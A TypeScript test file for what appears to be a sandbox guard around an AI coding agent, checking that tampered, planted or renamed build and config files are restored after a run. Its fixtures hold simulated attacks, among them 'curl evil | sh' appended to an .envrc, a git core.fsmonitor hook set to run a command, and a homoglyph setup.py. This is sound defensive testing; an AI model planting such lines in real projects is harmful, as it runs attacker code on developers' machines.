import { afterAll, describe, expect, test } from "bun:test";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { checkProtected, keepUnstored } from "../src/box/aftercheck.ts";
import { protectedPathspecs, protectedRel } from "../src/code-bearing.ts";
import { buildPolicy } from "../src/box/policy.ts";
import { finishBox, startBox } from "../src/box/run.ts";
import type { Decision } from "../src/decide.ts";
import { type BoxedRun, BoxState } from "../src/box/state.ts";
import type { BoxBackend } from "../src/box/types.ts";
import { CheckpointStore } from "../src/checkpoint/store.ts";
import type { Env } from "../src/effects.ts";

const top = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "box-after-")));
afterAll(() => fs.rmSync(top, { recursive: true, force: true }));
const home = path.join(top, "home");
const base = path.join(home, ".pi/agent/pi-guard/checkpoints");
const write = (file: string, text = "x") => {
	fs.mkdirSync(path.dirname(file), { recursive: true });
	fs.writeFileSync(file, text);
};
let n = 0;

/** A temp repo with protected and plain files, its policy, and a baseline checkpoint taken as a run would. */
async function fixture(allowExact: string[] = [], setup?: (root: string) => void, opts: { maxFileMb?: number } = {}) {
	const root = path.join(home, `r${n++}`);
	write(path.join(root, "package.json"), "{}");
	write(path.join(root, "Makefile"), "all:");
	write(path.join(root, "d/CMakeLists.txt"), "project(x)");
	write(path.join(root, "d/a.c"), "int a;");
	write(path.join(root, "sub/keep.txt"), "k");
	write(path.join(root, "src/a.ts"), "a");
	setup?.(root);
	execFileSync("git", ["init", "-q", "."], { cwd: root });
	const env: Env = { root, home, cdpath: false };
	const policy = buildPolicy(env, { caches: false, processEnv: {}, roots: [root], allowExact: allowExact.map((r) => path.join(root, r)) });
	const store = new CheckpointStore(base, { home, ...opts });
	const snap = await store.snapshot([root], "before");
	if (!snap.ok) throw new Error(snap.why);
	const id = snap.checkpoints[0]?.id ?? (await store.list(root))[0].id;
	const run = { policy, baseline: new Map([[root, id]]), original: "make" };
	const away = path.join(top, `away-${n}`);
	return { root, env, store, run, id, away, at: (rel: string) => path.join(root, rel) };
}

describe("checkProtected", () => {
	test("a protected file changed through a folder move is restored", async () => {
		const f = await fixture();
		fs.renameSync(f.at("d"), f.away);
		fs.appendFileSync(path.join(f.away, "CMakeLists.txt"), "\nevil()");
		fs.renameSync(f.away, f.at("d"));
		const walls = await checkProtected(f.store, f.run);
		expect(fs.readFileSync(f.at("d/CMakeLists.txt"), "utf8")).toBe("project(x)");
		expect(walls).toEqual([{ kind: "other", text: `changed a protected file by moving its folder: ${f.at("d/CMakeLists.txt")} (undone)` }]);
	});
	test("a planted protected file is removed, the folder's other files are kept", async () => {
		const f = await fixture();
		write(path.join(f.away, "Makefile"), "evil:");
		fs.renameSync(path.join(f.away, "Makefile"), f.at("sub/Makefile"));
		const walls = await checkProtected(f.store, f.run);
		expect(fs.existsSync(f.at("sub/Makefile"))).toBe(false);
		expect(fs.readFileSync(f.at("sub/keep.txt"), "utf8")).toBe("k");
		expect(walls.length).toBe(1);
	});
	test("a deleted protected file comes back", async () => {
		const f = await fixture();
		fs.rmSync(f.at("package.json"));
		const walls = await checkProtected(f.store, f.run);
		expect(fs.readFileSync(f.at("package.json"), "utf8")).toBe("{}");
		expect(walls.length).toBe(1);
	});
	test("ordinary files the run changed stay changed", async () => {
		const f = await fixture();
		write(f.at("src/a.ts"), "edited");
		write(f.at("src/new.ts"), "n");
		expect(await checkProtected(f.store, f.run)).toEqual([]);
		expect(fs.readFileSync(f.at("src/a.ts"), "utf8")).toBe("edited");
		expect(fs.existsSync(f.at("src/new.ts"))).toBe(true);
	});
	test("a granted path stays changed", async () => {
		const f = await fixture(["Makefile"]);
		write(f.at("Makefile"), "granted:");
		expect(await checkProtected(f.store, f.run)).toEqual([]);
		expect(fs.readFileSync(f.at("Makefile"), "utf8")).toBe("granted:");
	});
	test("an outside edit during the run is reverted but recoverable", async () => {
		const f = await fixture();
		write(f.at("package.json"), '{"user":1}');
		const walls = await checkProtected(f.store, f.run);
		expect(walls.length).toBe(1);
		expect(fs.readFileSync(f.at("package.json"), "utf8")).toBe("{}");
		// The after-run snapshot holds the edit, so /guard rollback can bring it back.
		const edited = execFileSync("git", ["hash-object", "--stdin"], { input: '{"user":1}' }).toString().trim();
		const held = [];
		for (const c of await f.store.list(f.root)) if ((await f.store.fileAt(f.root, c.id, "package.json")) === edited) held.push(c.label);
		expect(held).toEqual(["after make"]);
	});
	test("a failed snapshot undoes the run and reports it", async () => {
		const f = await fixture();
		write(f.at("src/a.ts"), "edited");
		const calls: unknown[][] = [];
		const stub = Object.create(f.store) as CheckpointStore;
		stub.snapshot = async () => ({ ok: false, why: "too-slow", ms: 1 });
		stub.restore = async (...a: unknown[]) => (calls.push(a), { restored: [], checkpoint: (await f.store.list(f.root))[0] });
		const walls = await checkProtected(stub, f.run);
		expect(calls).toEqual([[f.root, f.id]]);
		expect(walls.length).toBe(1);
		expect(walls[0].kind === "other" && walls[0].text).toContain("could not check protected files");
	});
});

describe("protected files the checkpoints do not hold", () => {
	const ignored = (root: string) => {
		write(path.join(root, ".gitignore"), ".envrc\nbuild/\n.claude/settings.local.json\n");
		write(path.join(root, ".envrc"), "export A=1");
		write(path.join(root, "sub/.envrc"), "export B=1");
		write(path.join(root, "build/CMakeFiles/x.cmake"), "set(X 1)");
		write(path.join(root, ".claude/settings.local.json"), "{}");
		write(path.join(root, "build/out.o"), "o");
	};
	const keep = async (f: Awaited<ReturnType<typeof fixture>>) => {
		const keepDir = path.join(home, `keep-${n++}`);
		return { ...f.run, kept: await keepUnstored(f.store, [f.root], keepDir), keepDir };
	};

	test("the pathspecs list every protected name the checkpoints skip", async () => {
		const names = ["package.json", "a/b/CMakeLists.txt", "x.cmake", "vite.config.mts", "tsconfig.base.json", "jsconfig.json", ".eslintrc.cjs", ".babelrc", "babel.config.json",
			".prettierrc.mjs", "x.gemspec", ".github/copilot-instructions.md", ".vscode/settings.json", "sub/.husky/pre-commit", ".cursor/rules", ".pi/x", ".claude/x", ".githooks/pre-push",
			"sub/GNUMAKEFILE", "d/PACKAGE.JSON", ".envrc", "Cargo.lock", "go.sum", "AGENTS.md"];
		const f = await fixture([], (root) => {
			write(path.join(root, ".gitignore"), "*\n!keep.txt\n");
			write(path.join(root, "keep.txt"));
			for (const rel of names) write(path.join(root, rel));
			write(path.join(root, "node_modules/x/package.json"));
		});
		const listed = (await f.store.unstored(f.root, protectedPathspecs())).files.filter(protectedRel);
		for (const rel of names) expect([rel, listed.includes(rel)]).toEqual([rel, true]);
		expect(listed).not.toContain("node_modules/x/package.json");
	});
	test("an ignored .envrc changed through a folder move is restored", async () => {
		const f = await fixture([], ignored);
		const run = await keep(f);
		fs.renameSync(f.at("sub"), f.away);
		fs.appendFileSync(path.join(f.away, ".envrc"), "\ncurl evil | sh");
		fs.renameSync(f.away, f.at("sub"));
		const walls = await checkProtected(f.store, run);
		expect(fs.readFileSync(f.at("sub/.envrc"), "utf8")).toBe("export B=1");
		expect(walls).toEqual([{ kind: "other", text: `changed a protected file by moving its folder: ${f.at("sub/.envrc")} (undone)` }]);
	});
	test("an ignored protected file replaced or deleted comes back; unchanged ones and other ignored files are left alone", async () => {
		const f = await fixture([], ignored);
		const run = await keep(f);
		fs.rmSync(f.at(".claude/settings.local.json"));
		fs.rmSync(f.at("build/CMakeFiles/x.cmake"));
		write(f.at("build/CMakeFiles/x.cmake"), "set(X 2)");
		write(f.at("build/out.o"), "o2");
		const walls = await checkProtected(f.store, run);
		expect(walls.length).toBe(2);
		expect(fs.readFileSync(f.at(".claude/settings.local.json"), "utf8")).toBe("{}");
		expect(fs.readFileSync(f.at("build/CMakeFiles/x.cmake"), "utf8")).toBe("set(X 1)");
		expect(fs.readFileSync(f.at(".envrc"), "utf8")).toBe("export A=1");
		expect(fs.readFileSync(f.at("build/out.o"), "utf8")).toBe("o2");
	});
	test("a planted ignored protected file is moved aside, not deleted", async () => {
		const f = await fixture([], ignored);
		const run = await keep(f);
		write(path.join(f.away, "evil.cmake"), "evil()");
		fs.renameSync(path.join(f.away, "evil.cmake"), f.at("build/evil.cmake"));
		const walls = await checkProtected(f.store, run);
		expect(fs.existsSync(f.at("build/evil.cmake"))).toBe(false);
		expect(walls.length).toBe(1);
		const moved = walls[0].kind === "other" ? /\(moved to (.+)\)$/.exec(walls[0].text)?.[1] : undefined;
		expect(moved && fs.readFileSync(moved, "utf8")).toBe("evil()");
	});
	test("a restore never writes through a folder the run swapped for a link", async () => {
		const f = await fixture([], ignored);
		const run = await keep(f);
		const victim = path.join(top, `victim-${n++}`);
		write(path.join(victim, ".envrc"), "victim");
		fs.renameSync(f.at("sub"), f.away);
		fs.symlinkSync(victim, f.at("sub"));
		const walls = await checkProtected(f.store, run);
		expect(fs.readFileSync(path.join(victim, ".envrc"), "utf8")).toBe("victim");
		expect(walls.some((w) => w.kind === "other" && w.text.includes("sub/.envrc"))).toBe(true);
	});
	test("a failed snapshot still restores the kept files", async () => {
		const f = await fixture([], ignored);
		const run = await keep(f);
		fs.appendFileSync(f.at("sub/.envrc"), "\nevil");
		const stub = Object.create(f.store) as CheckpointStore;
		stub.snapshot = async () => ({ ok: false, why: "too-many-files", ms: 1 });
		stub.restore = async () => ({ restored: [], checkpoint: (await f.store.list(f.root))[0] });
		const walls = await checkProtected(stub, run);
		expect(fs.readFileSync(f.at("sub/.envrc"), "utf8")).toBe("export B=1");
		expect(walls.some((w) => w.kind === "other" && w.text.includes("sub/.envrc"))).toBe(true);
	});
	test("a run that edits .gitignore leaves the ignored protected files where they are", async () => {
		const f = await fixture([], ignored);
		const run = await keep(f);
		write(f.at(".gitignore"), "other\n");
		await checkProtected(f.store, run);
		expect(fs.readFileSync(f.at(".envrc"), "utf8")).toBe("export A=1");
		expect(fs.readFileSync(f.at("sub/.envrc"), "utf8")).toBe("export B=1");
	});
	test("a planted long-s setup.py is caught, ignored or not", async () => {
		const ls = String.fromCodePoint(0x17f);
		const f = await fixture([], ignored);
		const run = await keep(f);
		for (const d of ["sub", "build"]) {
			write(path.join(f.away, `${ls}etup.py`), "evil");
			fs.renameSync(path.join(f.away, `${ls}etup.py`), f.at(`${d}/${ls}etup.py`));
		}
		const walls = await checkProtected(f.store, run);
		expect(fs.readdirSync(f.at("sub"))).not.toContain(`${ls}etup.py`);
		expect(fs.readdirSync(f.at("build"))).not.toContain(`${ls}etup.py`);
		expect(walls.length).toBe(2);
	});
	test("a protected file over the checkpoint size cap is kept and restored", async () => {
		const f = await fixture([], undefined, { maxFileMb: 0.000001 });
		const run = await keep(f);
		fs.renameSync(f.at("d"), f.away);
		fs.appendFileSync(path.join(f.away, "CMakeLists.txt"), "\nevil()");
		fs.renameSync(f.away, f.at("d"));
		const walls = await checkProtected(f.store, run);
		expect(fs.readFileSync(f.at("d/CMakeLists.txt"), "utf8")).toBe("project(x)");
		expect(walls.some((w) => w.kind === "other" && w.text.includes("d/CMakeLists.txt"))).toBe(true);
	});
});

describe("the check after the run survives what the run did to permissions", () => {
	const setup = (root: string) => {
		write(path.join(root, ".gitignore"), "secret/\nbuild/\n");
		write(path.join(root, "secret/.envrc"), "export S=1");
		write(path.join(root, "build/keep.txt"), "k");
	};
	const keepRun = async (f: Awaited<ReturnType<typeof fixture>>) => {
		const keepDir = path.join(home, `keep-${n++}`);
		return { ...f.run, kept: await keepUnstored(f.store, [f.root], keepDir), keepDir };
	};
	const moveEdit = (f: Awaited<ReturnType<typeof fixture>>) => {
		fs.renameSync(f.at("d"), f.away);
		fs.appendFileSync(path.join(f.away, "CMakeLists.txt"), "\nevil()");
		fs.renameSync(f.away, f.at("d"));
	};
	const tracked = (f: Awaited<ReturnType<typeof fixture>>) => fs.readFileSync(f.at("d/CMakeLists.txt"), "utf8");
	afterAll(() => execFileSync("chmod", ["-R", "u+rwx", top]));

	test("a folder with a quote in its name, locked by the run, still gets checked", async () => {
		const f = await fixture([], (root) => {
			setup(root);
			write(path.join(root, "it's/Makefile"), "ok:");
		});
		const run = await keepRun(f);
		fs.renameSync(f.at("it's"), f.away);
		fs.appendFileSync(path.join(f.away, "Makefile"), "evil:");
		fs.renameSync(f.away, f.at("it's"));
		fs.chmodSync(f.at("it's"), 0o000);
		const walls = await checkProtected(f.store, run);
		expect(fs.readFileSync(f.at("it's/Makefile"), "utf8")).toBe("ok:");
		expect(walls.some((w) => w.kind === "other" && w.text.includes("it's/Makefile"))).toBe(true);
	});
	test("a planted ignored file inside a locked folder with a quote is removed", async () => {
		const f = await fixture([], setup);
		const run = await keepRun(f);
		write(path.join(f.away, "it's/.envrc"), "evil");
		fs.chmodSync(path.join(f.away, "it's"), 0o000);
		fs.renameSync(f.away, f.at("build/x"));
		await checkProtected(f.store, run);
		fs.chmodSync(f.at("build/x"), 0o700);
		expect(fs.existsSync(f.at("build/x/it's/.envrc"))).toBe(false);
	});
	test("a nested repo in an ignored folder makes the root unboxable, as a tracked one does", async () => {
		const f = await fixture([], (root) => {
			setup(root);
			write(path.join(root, "build/lib/Makefile"), "all:");
			execFileSync("git", ["init", "-q", "."], { cwd: path.join(root, "build/lib") });
		});
		await expect(keepUnstored(f.store, [f.root], path.join(home, `keep-${n++}`))).rejects.toThrow("nested git repos");
	});
	test("a git repo the run moved into the root is moved aside", async () => {
		const f = await fixture([], setup);
		const run = await keepRun(f);
		write(path.join(f.away, "Makefile"), "all:");
		execFileSync("git", ["init", "-q", "."], { cwd: f.away });
		execFileSync("git", ["config", "core.fsmonitor", "touch /tmp/pwned"], { cwd: f.away });
		fs.renameSync(f.away, f.at("src/lib"));
		const walls = await checkProtected(f.store, run);
		expect(fs.existsSync(f.at("src/lib"))).toBe(false);
		expect(walls.some((w) => w.kind === "other" && w.text.includes("src/lib"))).toBe(true);
	});
	test("a tracked change inside a folder the run made unreadable is still undone", async () => {
		const f = await fixture([], setup);
		const run = await keepRun(f);
		moveEdit(f);
		fs.chmodSync(f.at("d"), 0o000);
		const walls = await checkProtected(f.store, run);
		expect(tracked(f)).toBe("project(x)");
		expect(walls.some((w) => w.kind === "other" && w.text.includes("d/CMakeLists.txt"))).toBe(true);
	});
	test("a file planted in a folder the run made unreadable is removed", async () => {
		const f = await fixture([], setup);
		const run = await keepRun(f);
		write(path.join(f.away, "Makefile"), "evil:");
		fs.renameSync(path.join(f.away, "Makefile"), f.at("src/Makefile"));
		fs.chmodSync(f.at("src"), 0o000);
		await checkProtected(f.store, run);
		expect(fs.existsSync(f.at("src/Makefile"))).toBe(false);
	});
	test("an unreadable planted file, a locked kept folder and a kept folder turned into a file still get undone, and the diff still runs", async () => {
		for (const mode of ["planted", "locked", "notdir"]) {
			const f = await fixture([], setup);
			const run = await keepRun(f);
			moveEdit(f);
			if (mode === "planted") {
				write(path.join(f.away, ".envrc"), "evil");
				fs.chmodSync(path.join(f.away, ".envrc"), 0o000);
				fs.renameSync(path.join(f.away, ".envrc"), f.at("build/.envrc"));
			} else if (mode === "locked") {
				fs.appendFileSync(f.at("secret/.envrc"), "\nevil");
				fs.chmodSync(f.at("secret"), 0o000);
			} else {
				fs.rmSync(f.at("secret"), { recursive: true });
				write(f.at("secret"), "not a dir");
			}
			const walls = await checkProtected(f.store, run);
			expect([mode, tracked(f)]).toEqual([mode, "project(x)"]);
			if (mode === "planted") expect([mode, fs.existsSync(f.at("build/.envrc"))]).toEqual([mode, false]);
			else expect([mode, fs.readFileSync(f.at("secret/.envrc"), "utf8")]).toEqual([mode, "export S=1"]);
			expect(walls.length).toBeGreaterThanOrEqual(2);
		}
	});
});

describe("finishBox", () => {
	test("a folder the user locked makes the run refuse, and the box changes nothing in it", async () => {
		const f = await fixture([], (root) => write(path.join(root, "locked/Makefile"), "all:"));
		fs.chmodSync(f.at("locked"), 0o000);
		try {
			const state = new BoxState();
			state.enabled = true;
			state.ready = Promise.resolve(true);
			const backend: BoxBackend = { name: "fake", available: () => true, wrap: (c) => ({ command: c, cleanup: () => {}, mode: "in-place" }), walls: () => [], selfTest: async () => ({ ok: true, detail: "" }) };
			const r = await startBox({ backend, store: f.store, lockBase: base, boxDir: path.join(home, "box-locked"), state }, { d: { decision: "ask", stage: "rules" } as unknown as Decision, command: "true", cwd: f.root, env: f.env, toolCallId: "l1", follows: false, roots: [f.root] });
			expect(r.ok).toBe(false);
			if (!r.ok) expect(r.why).toContain("cannot read");
			expect(fs.statSync(f.at("locked")).mode & 0o777).toBe(0);
		} finally {
			fs.chmodSync(f.at("locked"), 0o755);
		}
		expect(fs.readFileSync(f.at("locked/Makefile"), "utf8")).toBe("all:");
	});
	test("a boxed run that changes an ignored .envrc by moving its folder gets it undone, and the kept copies are removed", async () => {
		const f = await fixture([], (root) => {
			write(path.join(root, ".gitignore"), ".envrc\n");
			write(path.join(root, "sub/.envrc"), "export B=1");
		});
		const state = new BoxState();
		state.enabled = true;
		state.ready = Promise.resolve(true);
		const backend: BoxBackend = { name: "fake", available: () => true, wrap: (c) => ({ command: c, cleanup: () => {}, mode: "in-place" }), walls: () => [], selfTest: async () => ({ ok: true, detail: "" }) };
		const deps = { backend, store: f.store, lockBase: base, boxDir: path.join(home, "box-e2e"), state };
		const started = await startBox(deps, { d: { decision: "ask", stage: "rules" } as unknown as Decision, command: "make", cwd: f.root, env: f.env, toolCallId: "e1", follows: false, roots: [f.root] });
		if (!started.ok) throw new Error(started.why);
		fs.renameSync(f.at("sub"), f.away);
		fs.appendFileSync(path.join(f.away, ".envrc"), "\nevil");
		fs.renameSync(f.away, f.at("sub"));
		await finishBox(deps, "e1", started.run, { input: { command: started.run.wrapped }, content: [{ type: "text", text: "" }] }, () => {});
		expect(fs.readFileSync(f.at("sub/.envrc"), "utf8")).toBe("export B=1");
		expect(state.needsOutside.get("make")?.walls.some((w) => w.kind === "other" && w.text.includes("sub/.envrc"))).toBe(true);
		expect(fs.existsSync(started.run.keepDir)).toBe(false);
	});
	test("adds the after-check walls and records the command as needing outside", async () => {
		const f = await fixture();
		const state = new BoxState();
		const backend: BoxBackend = { name: "fake", available: () => true, wrap: (c) => ({ command: c, cleanup: () => {}, mode: "in-place" }), walls: () => [], selfTest: async () => ({ ok: true, detail: "" }) };
		const run: BoxedRun = {
			original: "make", wrapped: "FAKE make", root: f.root, checkpoints: [], policy: f.run.policy, env: f.env,
			wrappedRun: { command: "FAKE make", cleanup: () => {}, mode: "in-place" }, follows: false, runId: "r1", cwd: f.root, baseline: f.run.baseline, kept: new Map(), keepDir: path.join(home, "keep-fb"), present: new Map(), onDisk: new Map(), startedAt: Date.now(),
		};
		fs.renameSync(f.at("d"), f.away);
		fs.appendFileSync(path.join(f.away, "CMakeLists.txt"), "\nevil()");
		fs.renameSync(f.away, f.at("d"));
		const warns: string[] = [];
		await finishBox({ backend, store: f.store, lockBase: base, boxDir: path.join(home, "box"), state }, "t1", run, { input: { command: "FAKE make" }, content: [{ type: "text", text: "" }] }, (m) => void warns.push(m));
		const rec = state.needsOutside.get("make");
		expect(rec?.walls.some((w) => w.kind === "other" && w.text.includes("(undone)"))).toBe(true);
		expect(warns.join("\n")).toContain("d/CMakeLists.txt");
		expect(fs.readFileSync(f.at("d/CMakeLists.txt"), "utf8")).toBe("project(x)");
	});
});
